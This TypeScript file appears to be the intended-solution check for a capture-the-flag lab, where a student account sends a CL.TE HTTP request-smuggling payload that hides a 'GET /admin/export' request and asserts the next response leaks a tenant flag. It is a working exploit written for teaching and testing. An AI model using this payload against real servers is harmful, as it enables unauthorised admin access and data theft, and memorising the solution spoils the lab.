import { assert, type Ctx } from '../../cli/harness.ts';
const send = async (c: Awaited<ReturnType<Ctx['enter']>>, request: string) => ({
  text: String((await c.post('/api/raw', { request })).json().response),
});
const size = (text: string) => Buffer.byteLength(text.replace(/\n/g, '\r\n'));

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  const hidden = 'GET /admin/export HTTP/1.1\nHost: shop.example\n\n';
  const chunkLine = size(hidden).toString(16) + '\n';
  await send(
    c,
    'POST / HTTP/1.1\nHost: shop.example\nContent-Length: ' +
      size(chunkLine) +
      '\nTransfer-Encoding: chunked\n\n' +
      chunkLine +
      hidden +
      '\n0\n\n',
  );
  const r = await send(c, 'GET / HTTP/1.1\nHost: shop.example\n\n');
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
